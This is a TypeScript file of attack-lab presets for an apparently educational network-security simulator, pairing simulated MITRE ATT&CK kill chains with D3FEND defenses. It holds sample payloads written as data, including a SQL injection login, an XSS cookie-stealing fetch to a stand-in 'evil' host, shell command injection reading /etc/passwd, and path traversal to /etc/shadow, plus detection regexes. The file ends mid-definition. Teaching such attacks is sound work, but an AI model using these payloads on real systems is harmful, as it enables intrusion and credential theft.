import {
  createHardwareNode,
  NetworkLink,
  NetworkNode,
  PacketProtocol,
} from '@/simulation/networkEngine';
import { D3fendTechnique } from '@/simulation/d3fendMapping';
import { DEFAULT_XDP_CONFIG, XdpFilterConfig } from '@/simulation/wasmPacketHook';

export interface AttackKillChainStage {
  stage: 1 | 2 | 3;
  label: string;
  title: string;
  description: string;
  srcNodeId: string;
  dstNodeId: string;
  protocol: PacketProtocol;
  payload?: string;
}

export interface AttackDefenseSpec {
  targetNodeId: string;
  targetHostname: string;
  mode: 'wasm' | 'xdp' | 'mtls';
  wasmScript?: string;
  xdpConfig?: XdpFilterConfig;
  d3fendId: D3fendTechnique['id'];
  d3fendName: string;
  summary: string;
}

export interface AttackLearningGuide {
  objective: string;
  howToRunSteps: [string, string, string];
  whatToObserve: string[];
  remediationTakeaway: string;
}

export interface AttackTopologyPreset {
  attackId: string;
  title: string;
  mitreId: string;
  summary: string;
  nodes: NetworkNode[];
  links: NetworkLink[];
  killChain: [AttackKillChainStage, AttackKillChainStage, AttackKillChainStage];
  defense: AttackDefenseSpec;
  learningGuide: AttackLearningGuide;
}

function makeWebDmzNodes(webHost = 'app-prod-01', wafHost = 'waf-proxy-01'): {
  nodes: NetworkNode[];
  links: NetworkLink[];
} {
  const att = createHardwareNode('attacker', 40, 120, {
    id: 'n-att',
    hostname: 'kali-red-01',
    ip: '203.0.113.50',
    cidr: '203.0.113.0/24',
    securityZone: 'External WAN',
  });
  const rtr = createHardwareNode('router', 280, 120, {
    id: 'n-rtr',
    hostname: 'edge-rtr-01',
    ip: '10.0.0.1',
    cidr: '10.0.0.0/24',
    vlan: 'VLAN 5',
    securityZone: 'External WAN',
  });
  const waf = createHardwareNode('waf', 520, 120, {
    id: 'n-waf',
    hostname: wafHost,
    ip: '10.0.5.10',
    cidr: '10.0.5.0/24',
    vlan: 'VLAN 10',
    securityZone: 'DMZ',
    policies: {
      blockOwaspSqliXss: false,
      dropExternal5432: false,
      blockCloudMetadata: false,
      enableDpi: false,
      quarantineHost: false,
      customAclRules: [],
    },
  });
  const web = createHardwareNode('web-server', 760, 120, {
    id: 'n-web',
    hostname: webHost,
    ip: '10.0.10.20',
    cidr: '10.0.10.0/24',
    vlan: 'VLAN 10',
    securityZone: 'DMZ',
    spiffeId: 'spiffe://cybersim.local/ns/prod/sa/web-server',
  });
  const db = createHardwareNode('database', 1000, 120, {
    id: 'n-db',
    hostname: 'pg-vault-01',
    ip: '10.0.50.10',
    cidr: '10.0.50.0/24',
    vlan: 'VLAN 10',
    securityZone: 'Restricted Vault',
    spiffeId: 'spiffe://cybersim.local/ns/prod/sa/database',
  });
  const siem = createHardwareNode('siem', 520, 280, {
    id: 'n-siem',
    hostname: 'siem-soc-01',
    ip: '10.0.99.10',
    cidr: '10.0.99.0/24',
    vlan: 'VLAN 99',
    securityZone: 'Internal LAN',
  });

  const links: NetworkLink[] = [
    { id: 'l-1', srcNodeId: 'n-att', srcPort: 'eth0', dstNodeId: 'n-rtr', dstPort: 'wan0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 2 },
    { id: 'l-2', srcNodeId: 'n-rtr', srcPort: 'dmz0', dstNodeId: 'n-waf', dstPort: 'in0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 1 },
    { id: 'l-3', srcNodeId: 'n-waf', srcPort: 'out0', dstNodeId: 'n-web', dstPort: 'eth0', medium: 'ethernet', bandwidth: '10Gbps', latencyMs: 1 },
    { id: 'l-4', srcNodeId: 'n-web', srcPort: 'eth0', dstNodeId: 'n-db', dstPort: 'eth0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
    { id: 'l-5', srcNodeId: 'n-waf', srcPort: 'out0', dstNodeId: 'n-siem', dstPort: 'eth0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
  ];

  return { nodes: [att, rtr, waf, web, db, siem], links };
}

function makeNetworkPerimeterNodes(withVpn = false): {
  nodes: NetworkNode[];
  links: NetworkLink[];
} {
  const att = createHardwareNode('attacker', 40, 120, {
    id: 'n-att',
    hostname: 'kali-red-01',
    ip: '203.0.113.50',
    cidr: '203.0.113.0/24',
    securityZone: 'External WAN',
  });
  const fw = createHardwareNode('firewall', 280, 120, {
    id: 'n-fw',
    hostname: 'ngfw-01',
    ip: '10.0.1.1',
    cidr: '10.0.1.0/24',
    vlan: 'VLAN 10',
    securityZone: 'DMZ',
    policies: {
      blockOwaspSqliXss: false,
      dropExternal5432: false,
      blockCloudMetadata: false,
      enableDpi: false,
      quarantineHost: false,
      customAclRules: [],
    },
  });
  const mid = withVpn
    ? createHardwareNode('vpn-gateway', 520, 120, {
        id: 'n-mid',
        hostname: 'vpn-gw-01',
        ip: '10.0.2.1',
        cidr: '10.0.2.0/24',
        vlan: 'VLAN 15',
        securityZone: 'DMZ',
      })
    : createHardwareNode('switch', 520, 120, {
        id: 'n-mid',
        hostname: 'core-sw-01',
        ip: '10.0.10.2',
        cidr: '10.0.10.0/24',
        vlan: 'VLAN 20',
        securityZone: 'Internal LAN',
      });
  const app = createHardwareNode('web-server', 760, 120, {
    id: 'n-app',
    hostname: 'internal-app-01',
    ip: '10.0.10.20',
    cidr: '10.0.10.0/24',
    vlan: 'VLAN 20',
    securityZone: 'Internal LAN',
  });
  const idp = createHardwareNode('iam-idp', 520, 280, {
    id: 'n-idp',
    hostname: 'iam-idp-01',
    ip: '10.0.30.10',
    cidr: '10.0.30.0/24',
    vlan: 'VLAN 20',
    securityZone: 'Internal LAN',
  });
  const siem = createHardwareNode('siem', 280, 280, {
    id: 'n-siem',
    hostname: 'siem-soc-01',
    ip: '10.0.99.10',
    cidr: '10.0.99.0/24',
    vlan: 'VLAN 99',
    securityZone: 'Internal LAN',
  });

  const links: NetworkLink[] = [
    { id: 'l-1', srcNodeId: 'n-att', srcPort: 'eth0', dstNodeId: 'n-fw', dstPort: 'untrust0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 2 },
    { id: 'l-2', srcNodeId: 'n-fw', srcPort: 'trust0', dstNodeId: 'n-mid', dstPort: withVpn ? 'wan0' : 'gi0/1', medium: withVpn ? 'encrypted-vpn' : 'ethernet', bandwidth: '10Gbps', latencyMs: 1 },
    { id: 'l-3', srcNodeId: 'n-mid', srcPort: withVpn ? 'tunnel0' : 'gi0/2', dstNodeId: 'n-app', dstPort: 'eth0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
    { id: 'l-4', srcNodeId: 'n-mid', srcPort: withVpn ? 'tunnel0' : 'gi0/3', dstNodeId: 'n-idp', dstPort: 'eth0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
    { id: 'l-5', srcNodeId: 'n-fw', srcPort: 'mgmt0', dstNodeId: 'n-siem', dstPort: 'eth0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
  ];

  return { nodes: [att, fw, mid, app, idp, siem], links };
}

function makeEndpointVaultNodes(): {
  nodes: NetworkNode[];
  links: NetworkLink[];
} {
  const att = createHardwareNode('attacker', 40, 120, {
    id: 'n-att',
    hostname: 'c2-operator-01',
    ip: '203.0.113.77',
    cidr: '203.0.113.0/24',
    securityZone: 'External WAN',
  });
  const fw = createHardwareNode('firewall', 280, 120, {
    id: 'n-fw',
    hostname: 'ngfw-01',
    ip: '10.0.1.1',
    cidr: '10.0.1.0/24',
    securityZone: 'DMZ',
    policies: {
      blockOwaspSqliXss: false,
      dropExternal5432: false,
      blockCloudMetadata: false,
      enableDpi: false,
      quarantineHost: false,
      customAclRules: [],
    },
  });
  const lb = createHardwareNode('load-balancer', 520, 120, {
    id: 'n-lb',
    hostname: 'api-gw-01',
    ip: '10.0.4.10',
    cidr: '10.0.4.0/24',
    securityZone: 'DMZ',
  });
  const llm = createHardwareNode('llm-gateway', 760, 120, {
    id: 'n-llm',
    hostname: 'llm-gw-01',
    ip: '10.0.10.60',
    cidr: '10.0.10.0/24',
    securityZone: 'DMZ',
    spiffeId: 'spiffe://cybersim.local/ns/prod/sa/llm-gateway',
  });
  const db = createHardwareNode('database', 1000, 120, {
    id: 'n-db',
    hostname: 'pg-vault-01',
    ip: '10.0.50.10',
    cidr: '10.0.50.0/24',
    vlan: 'VLAN 50',
    securityZone: 'Restricted Vault',
    spiffeId: 'spiffe://cybersim.local/ns/prod/sa/database',
  });
  const trap = createHardwareNode('honeypot', 520, 280, {
    id: 'n-trap',
    hostname: 'canary-trap-01',
    ip: '10.0.10.250',
    cidr: '10.0.10.0/24',
    securityZone: 'Internal LAN',
  });

  const links: NetworkLink[] = [
    { id: 'l-1', srcNodeId: 'n-att', srcPort: 'eth0', dstNodeId: 'n-fw', dstPort: 'untrust0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 2 },
    { id: 'l-2', srcNodeId: 'n-fw', srcPort: 'trust0', dstNodeId: 'n-lb', dstPort: 'vip0', medium: 'fiber', bandwidth: '10Gbps', latencyMs: 1 },
    { id: 'l-3', srcNodeId: 'n-lb', srcPort: 'pool0', dstNodeId: 'n-llm', dstPort: 'api0', medium: 'ethernet', bandwidth: '10Gbps', latencyMs: 1 },
    { id: 'l-4', srcNodeId: 'n-llm', srcPort: 'model0', dstNodeId: 'n-db', dstPort: 'eth0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
    { id: 'l-5', srcNodeId: 'n-lb', srcPort: 'pool1', dstNodeId: 'n-trap', dstPort: 'decoy0', medium: 'ethernet', bandwidth: '1Gbps', latencyMs: 1 },
  ];

  return { nodes: [att, fw, lb, llm, db, trap], links };
}

function buildWebBlueprint(
  attackId: string,
  title: string,
  mitreId: string,
  summary: string,
  exploitProtocol: PacketProtocol,
  exploitPayload: string,
  wasmPattern: string,
  d3fendId: D3fendTechnique['id'],
  d3fendName: string,
  defenseSummary: string
): AttackTopologyPreset {
  const { nodes, links } = makeWebDmzNodes();
  return {
    attackId,
    title,
    mitreId,
    summary,
    nodes,
    links,
    killChain: [
      {
        stage: 1,
        label: '1. Recon',
        title: 'Perimeter Endpoint & Port Discovery',
        description: 'Attacker probes edge-rtr-01 and waf-proxy-01 on :443 to fingerprint exposed web routes.',
        srcNodeId: 'n-att',
        dstNodeId: 'n-web',
        protocol: 'HTTPS',
        payload: 'GET /api/v1/health HTTP/1.1 (Service Fingerprint)',
      },
      {
        stage: 2,
        label: '2. Exploit',
        title: `Deliver ${exploitProtocol} Payload Across WAF`,
        description: `Exploit traverses NAT at edge-rtr-01 (TTL-1) and hits app-prod-01 while WAF inspection is disabled.`,
        srcNodeId: 'n-att',
        dstNodeId: 'n-web',
        protocol: exploitProtocol,
        payload: exploitPayload,
      },
      {
        stage: 3,
        label: '3. Lateral Pivot',
        title: 'Pivot to Crown-Jewel Database Vault',
        description: 'Compromised app-prod-01 pivots east-west over VLAN 50 to extract records from pg-vault-01.',
        srcNodeId: 'n-web',
        dstNodeId: 'n-db',
        protocol: 'SQLI',
        payload: 'SELECT * FROM customer_credentials; -- East-West Pivot',
      },
    ],
    defense: {
      targetNodeId: 'n-waf',
      targetHostname: 'waf-proxy-01',
      mode: 'wasm',
      wasmScript: `function inspectPacket(packet, node) {\n  if (packet.protocol === '${exploitProtocol}' || /${wasmPattern}/i.test(packet.payload)) {\n    return { action: 'DROP', reason: 'Wasm DPI (${d3fendId}) blocked ${title} on ' + node.label };\n  }\n  return { action: 'ALLOW', reason: 'Clean traffic' };\n}`,
      d3fendId,
      d3fendName,
      summary: defenseSummary,
    },
    learningGuide: {
      objective: `Observe how ${title} (${mitreId}) traverses an unconfigured WAF (waf-proxy-01) to compromise app-prod-01 and pivot to pg-vault-01.`,
      howToRunSteps: [
        "Step 1: Click 'Simulate Full Attack Path' (or step through '1. Recon' → '2. Exploit') to watch the WAN probe cross edge-rtr-01.",
        "Step 2: Inspect the red 'COMPROMISED' ring on app-prod-01 and the TTL/NAT delivery banner as the east-west pivot reaches pg-vault-01.",
        `Step 3: Click 'Toggle Defense Mitigation' ON to arm QuickJS Wasm DPI (${d3fendId}) on waf-proxy-01, then re-run to watch it block in real time.`,
      ],
      whatToObserve: [
        'TTL decrements at edge-rtr-01 (64 → 63) and NAT source IP rewrite (203.0.113.50 → 10.0.0.1)',
        `Protocol transition from benign HTTPS recon to ${exploitProtocol} exploit & east-west SQLI pivot`,
        `MITRE ATT&CK ${mitreId} countered by MITRE D3FEND ${d3fendId} (${d3fendName})`,
      ],
      remediationTakeaway: defenseSummary,
    },
  };
}

function buildNetworkBlueprint(
  attackId: string,
  title: string,
  mitreId: string,
  summary: string,
  exploitProtocol: PacketProtocol,
  exploitPayload: string,
  mode: 'wasm' | 'xdp',
  d3fendId: D3fendTechnique['id'],
  d3fendName: string,
  defenseSummary: string,
  withVpn = false,
  wasmRegex = 'flood|spoof|exfil|c2|beacon'
): AttackTopologyPreset {
  const { nodes, links } = makeNetworkPerimeterNodes(withVpn);
  return {
    attackId,
    title,
    mitreId,
    summary,
    nodes,
    links,
    killChain: [
      {
        stage: 1,
        label: '1. Recon',
        title: 'Perimeter Topology & Port Probe',
        description: 'Attacker maps ngfw-01 ingress ports and internal VLAN switching paths.',
        srcNodeId: 'n-att',
        dstNodeId: 'n-app',
        protocol: 'HTTPS',
        payload: 'SYN Probe -> 10.0.10.20:443 (Perimeter Discovery)',
      },
      {
        stage: 2,
        label: '2. Exploit',
        title: `Execute ${title} Across Network Fabric`,
        description: `Malicious ${exploitProtocol} frames traverse ngfw-01 toward internal LAN targets.`,
        srcNodeId: 'n-att',
        dstNodeId: 'n-app',
        protocol: exploitProtocol,
        payload: exploitPayload,
      },
      {
        stage: 3,
        label: '3. Lateral Pivot',
        title: 'Escalate to Identity Provider (iam-idp-01)',
        description: 'Attacker pivots from internal-app-01 to iam-idp-01 to harvest directory tokens.',
        srcNodeId: 'n-app',
        dstNodeId: 'n-idp',
        protocol: 'C2_BEACON',
        payload: 'Lateral Token Harvest -> iam-idp-01:389',
      },
    ],
    defense: {
      targetNodeId: 'n-fw',
      targetHostname: 'ngfw-01',
      mode,
      xdpConfig: mode === 'xdp' ? { ...DEFAULT_XDP_CONFIG, rateLimitPps: 100, dropSynFlood: true } : undefined,
      wasmScript:
        mode === 'wasm'
          ? `function inspectPacket(packet, node) {\n  if (packet.protocol === '${exploitProtocol}' || /${wasmRegex}/i.test(packet.payload)) {\n    return { action: 'DROP', reason: 'NGFW Wasm DPI (${d3fendId}) blocked ${title} on ' + node.label };\n  }\n  return { action: 'ALLOW', reason: 'Clean traffic' };\n}`
          : undefined,
      d3fendId,
      d3fendName,
      summary: defenseSummary,
    },
    learningGuide: {
      objective: `Trace how ${title} (${mitreId}) traverses ngfw-01 toward internal LAN services and attempts an identity pivot to iam-idp-01.`,
      howToRunSteps: [
        "Step 1: Click 'Simulate Full Attack Path' or '1. Recon' to trace the initial perimeter probe across ngfw-01.",
        `Step 2: Watch Stage 2 (${exploitProtocol}) compromise internal-app-01 and trigger the Stage 3 lateral beacon toward iam-idp-01.`,
        `Step 3: Toggle 'Defense Mitigation' ON to activate ${mode === 'xdp' ? 'Stage 1 eBPF/XDP fast-path' : 'QuickJS Wasm DPI'} (${d3fendId}) on ngfw-01 and re-run.`,
      ],
      whatToObserve: [
        'Perimeter NAT translation at ngfw-01 (10.0.1.1) and hop-by-hop TTL decrement',
        mode === 'xdp'
          ? 'Pre-handshake XDP_DROPPED verdict dropping volumetric SYN_FLOOD bursts in <0.05ms'
          : `L7 Wasm DPI inspection dropping ${exploitProtocol} frames at the perimeter`,
        `MITRE ATT&CK ${mitreId} countered by MITRE D3FEND ${d3fendId} (${d3fendName})`,
      ],
      remediationTakeaway: defenseSummary,
    },
  };
}

function buildVaultBlueprint(
  attackId: string,
  title: string,
  mitreId: string,
  summary: string,
  stage2Protocol: PacketProtocol,
  stage2Payload: string,
  mode: 'wasm' | 'mtls',
  d3fendId: D3fendTechnique['id'],
  d3fendName: string,
  defenseSummary: string,
  wasmRegex = 'beacon|exfil|ransom|overflow|passwd|shadow|lora|prompt'
): AttackTopologyPreset {
  const { nodes, links } = makeEndpointVaultNodes();
  return {
    attackId,
    title,
    mitreId,
    summary,
    nodes,
    links,
    killChain: [
      {
        stage: 1,
        label: '1. Recon',
        title: 'External Gateway Enumeration',
        description: 'Threat actor probes ngfw-01 and api-gw-01 to locate inference and vault endpoints.',
        srcNodeId: 'n-att',
        dstNodeId: 'n-llm',
        protocol: 'HTTPS',
        payload: 'GET /v1/models HTTP/1.1 (API Enumeration)',
      },
      {
        stage: 2,
        label: '2. Exploit',
        title: `Trigger ${title} on DMZ Workload`,
        description: `Payload bypasses unhardened perimeter and compromises llm-gw-01.`,
        srcNodeId: 'n-att',
        dstNodeId: 'n-llm',
        protocol: stage2Protocol,
        payload: stage2Payload,
      },
      {
        stage: 3,
        label: '3. Lateral Pivot',
        title: 'East-West Exfiltration to pg-vault-01',
        description: 'Compromised DMZ host attempts unauthorized east-west connection into Restricted Vault.',
        srcNodeId: 'n-llm',
        dstNodeId: 'n-db',
        protocol: 'C2_BEACON',
        payload: 'East-West Vault Access -> pg-vault-01:5432',
      },
    ],
    defense: {
      targetNodeId: mode === 'mtls' ? 'n-db' : 'n-fw',
      targetHostname: mode === 'mtls' ? 'pg-vault-01' : 'ngfw-01',
      mode,
      wasmScript:
        mode === 'wasm'
          ? `function inspectPacket(packet, node) {\n  if (packet.protocol === '${stage2Protocol}' || /${wasmRegex}/i.test(packet.payload)) {\n    return { action: 'DROP', reason: 'Wasm DPI (${d3fendId}) blocked ${title} on ' + node.label };\n  }\n  return { action: 'ALLOW', reason: 'Clean traffic' };\n}`
          : undefined,
      d3fendId,
      d3fendName,
      summary: defenseSummary,
    },
    learningGuide: {
      objective: `Examine how ${title} (${mitreId}) compromises a DMZ workload (llm-gw-01) and pivots east-west toward the Restricted Vault (pg-vault-01).`,
      howToRunSteps: [
        "Step 1: Click 'Simulate Full Attack Path' to watch the external probe pass ngfw-01 and api-gw-01.",
        "Step 2: Observe the red 'COMPROMISED' badge on llm-gw-01 and the Stage 3 east-west C2_BEACON toward pg-vault-01.",
        `Step 3: Toggle 'Defense Mitigation' ON to enforce ${mode === 'mtls' ? 'SPIFFE / mTLS Zero-Trust' : 'Wasm DPI'} (${d3fendId}) on ${mode === 'mtls' ? 'pg-vault-01' : 'ngfw-01'} and re-run.`,
      ],
      whatToObserve: [
        'Multi-hop traversal from External WAN → DMZ → Restricted Vault',
        mode === 'mtls'
          ? 'Zero-Trust MTLS_HANDSHAKE_FAILED rejection when a compromised DMZ host attempts to pivot into pg-vault-01'
          : `Perimeter Wasm DPI dropping ${stage2Protocol} payloads before DMZ compromise`,
        `MITRE ATT&CK ${mitreId} countered by MITRE D3FEND ${d3fendId} (${d3fendName})`,
      ],
      remediationTakeaway: defenseSummary,
    },
  };
}

export const ATTACK_TOPOLOGY_PRESETS: Record<string, AttackTopologyPreset> = {
  // Web Labs
  sqli: buildWebBlueprint(
    'sqli',
    'SQL Injection (SQLi)',
    'T1190',
    'Traces unvalidated SQL tautologies from External WAN through edge-rtr-01 and waf-proxy-01 to pg-vault-01.',
    'SQLI',
    "POST /api/v1/auth/login {\"username\":\"admin' OR '1'='1' --\"}",
    "UNION\\s+SELECT|OR\\s+'1'='1",
    'D3-NTF',
    'Network Traffic Filtering',
    'Enables QuickJS Wasm L7 inspection on waf-proxy-01 to drop SQL tautologies and UNION SELECT payloads before they reach app-prod-01.'
  ),
  xss: buildWebBlueprint(
    'xss',
    'Cross-Site Scripting (XSS)',
    'T1059.007',
    'Demonstrates malicious script injection through the DMZ reverse proxy and subsequent session theft.',
    'XSS',
    'POST /api/v1/tickets {"comment":"<img src=x onerror=fetch(\'//evil/?c=\'+document.cookie)>"}',
    '<script|onerror=|javascript:',
    'D3-ITF',
    'Inbound Traffic Filtering',
    'Enables inbound L7 Wasm sanitization on waf-proxy-01 to reject HTML/JS event-handler payloads.'
  ),
  csrf: buildWebBlueprint(
    'csrf',
    'Cross-Site Request Forgery (CSRF)',
    'T1566',
    'Models forged state-changing POST requests crossing the DMZ WAF without anti-CSRF origin validation.',
    'XSS',
    'POST /api/v1/transfer Origin: https://evil.example (Missing X-CSRF-Token)',
    'evil\\.example|Missing\\s+X-CSRF-Token',
    'D3-ITF',
    'Inbound Traffic Filtering',
    'Enforces strict Origin/CSRF header verification in Wasm DPI on waf-proxy-01.'
  ),
  'session-hijacking': buildWebBlueprint(
    'session-hijacking',
    'Session Hijacking',
    'T1539',
    'Simulates stolen session cookie replay from an external WAN attacker IP across the DMZ.',
    'SSRF',
    'GET /api/v1/admin Cookie: SID=stolen_admin_token_99182',
    'stolen_admin_token|SID=',
    'D3-NTF',
    'Network Traffic Filtering',
    'Blocks replayed/anomalous session tokens at waf-proxy-01 via L7 Wasm inspection.'
  ),
  idor: buildWebBlueprint(
    'idor',
    'Insecure Direct Object Reference (IDOR)',
    'T1078',
    'Enumerates sequential user object IDs across app-prod-01 to exfiltrate vault records.',
    'SSRF',
    'GET /api/v1/invoices?account_id=1001 (Unauthorized Object Enumeration)',
    'account_id=1001|Object\\s+Enumeration',
    'D3-NTF',
    'Network Traffic Filtering',
    'Enforces L7 object-level authorization checks at waf-proxy-01 before forwarding to app-prod-01.'
  ),
  'command-injection': buildWebBlueprint(
    'command-injection',
    'OS Command Injection',
    'T1059',
    'Injects shell metacharacters into app-prod-01 diagnostic endpoints, enabling vault pivot.',
    'SQLI',
    'POST /api/v1/ping {"host":"127.0.0.1; cat /etc/passwd && whoami"}',
    ';\\s*cat|&&\\s*whoami|\\$\\(',
    'D3-ITF',
    'Inbound Traffic Filtering',
    'Drops shell metacharacter command-chaining payloads at waf-proxy-01.'
  ),
  'path-traversal': buildWebBlueprint(
    'path-traversal',
    'Path Traversal (LFI)',
    'T1005',
    'Traverses directory boundaries (`../../`) on app-prod-01 to read local secrets.',
    'SSRF',
    'GET /api/v1/files?path=../../../../etc/shadow HTTP/1.1',
    '\\.\\.\\/|etc\\/shadow|etc\\/passwd',
    'D3-ITF',
    'Inbound Traffic Filtering',
    'Blocks dot-dot-slash directory traversal sequences in QuickJS Wasm on waf-proxy-01.'
  ),
  'brute-force': buildWebBlueprint(
    'brute-force',
    'Credential Brute Force',
    'T1110',
    'High-velocity login attempts targeting app-prod-01 authentication endpoints.',
    'SYN_FLOOD',
    'POST /api/v1/auth/login (Burst Credential Stuffing x500/min)',
    'Credential\\s+Stuffing|auth\\/login',
    'D3-NTF',
    'Network Traffic Filtering',
    'Enforces Wasm authentication rate-limiting on waf-proxy-01 to drop credential bursts.'
  ),

  // Network Labs
  'port-scan': buildNetworkBlueprint(
    'port-scan',
    'Network Port Scanning',
    'T1046',
    'Traces TCP SYN reconnaissance probes hitting ngfw-01 across internal LAN subnets.',
    'SYN_FLOOD',
    'TCP [SYN] Port Sweep 22, 80, 443, 389, 5432',
    'xdp',
    'D3-NTF',
    'Network Traffic Filtering',
    'Activates Stage 1 eBPF/XDP fast-path filtering on ngfw-01 to drop port-sweep SYN bursts pre-handshake.'
  ),
  'packet-sniffing': buildNetworkBlueprint(
    'packet-sniffing',
    'Cleartext Packet Sniffing',
    'T1040',
    'Demonstrates cleartext credential interception on an unencrypted LAN switch segment.',
    'ARP_SPOOF',
    'Promiscuous Tap: Cleartext HTTP Basic Auth Intercepted',
    'wasm',
    'D3-ET',
    'Encrypted Tunnels',
    'Enforces encrypted tunnel / TLS inspection on ngfw-01 to eliminate cleartext credential exposure.',
    true,
    'Cleartext|Basic\\s+Auth'
  ),
  'arp-spoofing': buildNetworkBlueprint(
    'arp-spoofing',
    'ARP Cache Poisoning (MitM)',
    'T1557.002',
    'Spoofs gratuitous ARP replies on core-sw-01 to intercept east-west LAN traffic.',
    'ARP_SPOOF',
    'ARP Reply: 10.0.10.1 is-at 00:0c:29:aa:bb:cc (Gratuitous Spoof)',
    'wasm',
    'D3-BDI',
    'Broadcast Domain Isolation',
    'Enables Dynamic ARP Inspection & Wasm L2/L3 spoof filtering on ngfw-01.'
  ),
  'dns-spoofing': buildNetworkBlueprint(
    'dns-spoofing',
    'DNS Spoofing & Tunneling',
    'T1557.001',
    'Redirects internal DNS queries and exfiltrates data via high-entropy TXT records.',
    'DNS_TUNNEL',
    'DNS Standard Query TXT 435942455253494d.exfil.c2.local',
    'wasm',
    'D3-DNSAL',
    'DNS Allowlisting',
    'Enforces DNS Allowlisting & high-entropy TXT query blocking on ngfw-01.',
    false,
    'exfil|c2\\.local|DNS'
  ),
  'syn-flood': buildNetworkBlueprint(
    'syn-flood',
    'TCP SYN Flood (DDoS)',
    'T1498.001',
    'Floods ngfw-01 with spoofed half-open TCP SYN packets to exhaust state tables.',
    'SYN_FLOOD',
    'TCP [SYN] Seq=0 Win=64240 (Spoofed Flood Burst x1000)',
    'xdp',
    'D3-ITF',
    'Inbound Traffic Filtering',
    'Enables eBPF/XDP fast-path rate-limiting on ngfw-01 to drop SYN_FLOOD in <0.05ms before TCP handshake allocation.'
  ),
  'ssl-stripping': buildNetworkBlueprint(
    'ssl-stripping',
    'SSL/TLS Stripping & Downgrade',
    'T1557',
    'Downgrades HTTPS sessions to cleartext HTTP or weak classical TLS ciphers.',
    'QUANTUM_PROBE',
    'TLS Downgrade Probe -> Stripped HTTPS to HTTP/1.0',
    'wasm',
    'D3-ET',
    'Encrypted Tunnels',
    'Enforces strict HTTPS/HSTS and encrypted tunnel verification on ngfw-01.',
    true,
    'Downgrade|Stripped|TLS_RSA'
  ),
  'dummy-demo': buildNetworkBlueprint(
    'dummy-demo',
    'Network Reconnaissance Demo',
    'T1046',
    'Introductory perimeter scan and firewall policy verification topology.',
    'SYN_FLOOD',
    'TCP [SYN] Recon Sweep -> 10.0.10.20:443',
    'xdp',
    'D3-NTF',
    'Network Traffic Filtering',
    'Activates eBPF/XDP fast-path filtering on ngfw-01.'
  ),

  // Social Engineering Labs
  phishing: buildVaultBlueprint(
    'phishing',
    'Spearphishing & Malicious Callback',
    'T1566',
    'Models initial phishing payload delivery followed by outbound C2 callback from DMZ to WAN.',
    'C2_BEACON',
    'TLSv1.3 Phish Dropper Beacon -> cmd=harvest_tokens',
    'wasm',
    'D3-DNSDL',
    'DNS Denylisting',
    'Blocks malicious C2 callback beacons at ngfw-01 via QuickJS Wasm DPI.'
  ),
  'fake-login': buildVaultBlueprint(
    'fake-login',
    'Credential Harvesting Portal',
    'T1056.003',
    'Captures SSO credentials via spoofed login portal and replays them against internal APIs.',
    'PROMPT_INJECTION',
    'POST /oauth/login {"user":"corp_admin","token":"harvested_cred"}',
    'wasm',
    'D3-NTF',
    'Network Traffic Filtering',
    'Drops harvested credential replay traffic at ngfw-01.',
    'harvested_cred|oauth\\/login'
  ),

  // System & Malware Labs
  'buffer-overflow': buildVaultBlueprint(
    'buffer-overflow',
    'Stack Buffer Overflow (RCE)',
    'T1203',
    'Sends oversized binary shellcode payload through api-gw-01 to gain RCE and pivot to pg-vault-01.',
    'MODEL_EXFIL',
    'POST /v1/parse {"buf":"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\\x90\\x90\\xcc"}',
    'wasm',
    'D3-ITF',
    'Inbound Traffic Filtering',
    'Drops oversized NOP-sled / shellcode payloads at ngfw-01.',
    'AAAA|\\\\x90'
  ),
  ransomware: buildVaultBlueprint(
    'ransomware',
    'Ransomware Staging & Vault Encryption',
    'T1486',
    'Demonstrates C2 key-exchange beacon followed by east-west encryption attempts against pg-vault-01.',
    'C2_BEACON',
    'TLSv1.3 Ransomware Key Exchange -> encrypt_vault=true',
    'mtls',
    'D3-BDI',
    'Broadcast Domain Isolation',
    'Enforces SPIFFE / mTLS Zero-Trust identity on pg-vault-01 so compromised DMZ hosts fail east-west handshakes (MTLS_HANDSHAKE_FAILED).'
  ),
  'lateral-movement': buildVaultBlueprint(
    'lateral-movement',
    'East-West Lateral Movement',
    'T1021',
    'Compromised DMZ workload attempts unauthorized east-west pivot into Restricted Vault.',
    'C2_BEACON',
    'SMB/Postgres Lateral Pivot -> 10.0.50.10:5432',
    'mtls',
    'D3-BDI',
    'Broadcast Domain Isolation',
    'Enforces SPIFFE / mTLS Zero-Trust verification on pg-vault-01 to reject compromised lateral pivots.'
  ),
  'privilege-escalation': buildVaultBlueprint(
    'privilege-escalation',
    'Privilege Escalation & Admin Pivot',
    'T1548.001',
    'Escalates local service privileges on DMZ host and attempts privileged DB vault access.',
    'MODEL_EXFIL',
    'POST /v1/admin/exec {"cmd":"sudo su - postgres && pg_dump"}',
    'mtls',
    'D3-BDI',
    'Broadcast Domain Isolation',
    'Enforces SPIFFE / mTLS workload identity on pg-vault-01 to block unverified privileged pivots.'
  ),
  'keylogger-trojan': buildVaultBlueprint(
    'keylogger-trojan',
    'Keylogger Trojan Exfiltration',
    'T1056.001',
    'Exfiltrates captured keystrokes via periodic C2 beacons across ngfw-01.',
    'C2_BEACON',
    'POST /telemetry/sync {"keystrokes":"admin:SuperSecret!2026"}',
    'wasm',
    'D3-DNSDL',
    'DNS Denylisting',
    'Blocks periodic keystroke exfiltration beacons at ngfw-01 via Wasm DPI.',
    'keystrokes|beacon|sync'
  ),

  // Cryptography Labs
  'password-cracking': buildNetworkBlueprint(
    'password-cracking',
    'Offline Password & Credential Attack',
    'T1110.002',
    'Probes authentication services and exfiltrates weak password hashes.',
    'C2_BEACON',
    'Exfiltrate /etc/shadow hashes -> crack_bcrypt_cost4',
    'wasm',
    'D3-NTF',
    'Network Traffic Filtering',
    'Blocks unauthorized hash exfiltration traffic at ngfw-01.',
    false,
    'shadow|crack_bcrypt|exfiltrate'
  ),
  'hash-cracking': buildNetworkBlueprint(
    'hash-cracking',
    'Unsalted Hash & Rainbow Table Attack',
    'T1110.002',
    'Intercepts unsalted MD5/SHA1 digests traversing internal LAN links.',
    'C2_BEACON',
